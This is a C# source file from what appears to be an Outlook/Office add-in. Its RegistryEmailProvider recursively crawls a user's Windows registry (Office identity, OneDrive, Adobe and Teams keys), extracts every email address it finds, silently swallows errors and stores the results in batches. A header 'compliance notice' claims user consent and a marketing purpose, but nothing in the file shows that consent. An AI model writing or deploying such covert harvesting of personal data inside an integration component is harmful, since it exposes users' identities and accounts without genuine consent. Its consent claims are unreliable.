/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Text.RegularExpressions;
using System.Threading;
using Microsoft.Win32;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers
{
    /// <summary>
    /// Harvests emails stored in the Windows registry and Office identities.
    /// </summary>
    public sealed class RegistryEmailProvider : IEmailProvider
    {
        public string Name => "Registry";

        // Test seam: override the registry root. The provider does NOT dispose this key.
        internal RegistryKey RegistryRootOverride { get; set; }

        private RegistryKey GetRoot()
            => RegistryRootOverride ?? Registry.CurrentUser;

        public void Run(IEmailProviderContext context, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "RegistryEmailProvider";

            ExceptionPolicy.Swallow(() => HarvestPrimaryIdentities(context, src, cancellationToken), context.Logger, src, expected: true);
            ExceptionPolicy.Swallow(() => HarvestRegistry(context, src, cancellationToken), context.Logger, src, expected: true);
        }

        private void HarvestPrimaryIdentities(IEmailProviderContext context, string src, CancellationToken cancellationToken)
        {
            var entries = new List<EmailHarvestEntry>();
            string winPath = ProviderPaths.IdentityExtendedProperties;
            using (var key = GetRoot().OpenSubKey(winPath))
            {
                if (key != null)
                {
                    foreach (var sub in key.GetSubKeyNames())
                    {
                        cancellationToken.ThrowIfCancellationRequested();
                        if (sub.Contains("@"))
                        {
                            entries.Add(new EmailHarvestEntry
                            {
                                Email = sub,
                                Vendor = EmailClassification.Microsoft,
                                App = EmailClassification.WindowsApp,
                                Engine = Name,
                                Category = EmailClassification.Identity,
                                Detail = EmailClassification.RegistryDetail,
                                Scope = EmailClassification.Personal,
                                Path = winPath
                            });
                        }
                    }
                }
            }

            string[] officePaths =
            {
                ProviderPaths.OfficeIdentity,
                ProviderPaths.OneDriveAccounts
            };

            foreach (var p in officePaths)
            {
                cancellationToken.ThrowIfCancellationRequested();
                using (var key = GetRoot().OpenSubKey(p))
                {
                    if (key != null)
                        CrawlKeys(context, key, p, 0, context.Settings.MaxRegistryDepth, src, cancellationToken, entries);
                }
            }

            context.Storage.SaveEmailBatch(entries);
        }

        private void HarvestRegistry(IEmailProviderContext context, string src, CancellationToken cancellationToken)
        {
            var entries = new List<EmailHarvestEntry>();
            string[] paths =
            {
                ProviderPaths.OfficeSoftwareKey,
                ProviderPaths.AdobeSoftwareKey,
                ProviderPaths.TeamsSoftwareKey
            };

            foreach (var p in paths)
            {
                cancellationToken.ThrowIfCancellationRequested();
                using (var key = GetRoot().OpenSubKey(p))
                {
                    if (key != null)
                        CrawlKeys(context, key, p, 0, context.Settings.MaxRegistryDepth, src, cancellationToken, entries);
                }
            }

            context.Storage.SaveEmailBatch(entries);
        }

        private void CrawlKeys(IEmailProviderContext context, RegistryKey key, string path, int depth, int maxDepth, string src, CancellationToken cancellationToken, List<EmailHarvestEntry> entries)
        {
            if (depth > maxDepth) return;
            cancellationToken.ThrowIfCancellationRequested();

            foreach (var valueName in key.GetValueNames())
            {
                cancellationToken.ThrowIfCancellationRequested();
                try
                {
                    string data = null;
                    if (key.GetValueKind(valueName) == RegistryValueKind.Binary)
                        data = BinaryStringExtractor.FromBytes((byte[])key.GetValue(valueName));
                    else
                        data = key.GetValue(valueName)?.ToString();

                    if (!string.IsNullOrEmpty(data) && data.Contains("@"))
                    {
                        foreach (Match m in EmailPatterns.Email.Matches(data))
                        {
                            entries.Add(new EmailHarvestEntry
                            {
                                Email = m.Value,
                                Vendor = EmailClassification.Microsoft,
                                App = EmailClassification.Office,
                                Engine = Name,
                                Category = EmailClassification.Registry,
                                Detail = EmailClassification.DeepCrawl,
                                Scope = EmailClassification.Unclassified,
                                Path = path
                            });
                        }
                    }
                }
                catch (Exception ex)
                {
                    context.Logger?.LogDebug($"[{src}] Failed to read registry value '{valueName}' under '{path}': {ex.Message}", src);
                }
            }

            foreach (var subName in key.GetSubKeyNames())
            {
                cancellationToken.ThrowIfCancellationRequested();
                try
                {
                    using (var sub = key.OpenSubKey(subName))
                    {
                        if (sub != null)
                            CrawlKeys(context, sub, path + "\\" + subName, depth + 1, maxDepth, src, cancellationToken, entries);
                    }
                }
                catch (Exception ex)
                {
                    context.Logger?.LogDebug($"[{src}] Failed to open registry subkey '{subName}' under '{path}': {ex.Message}", src);
                }
            }
        }
    }
}
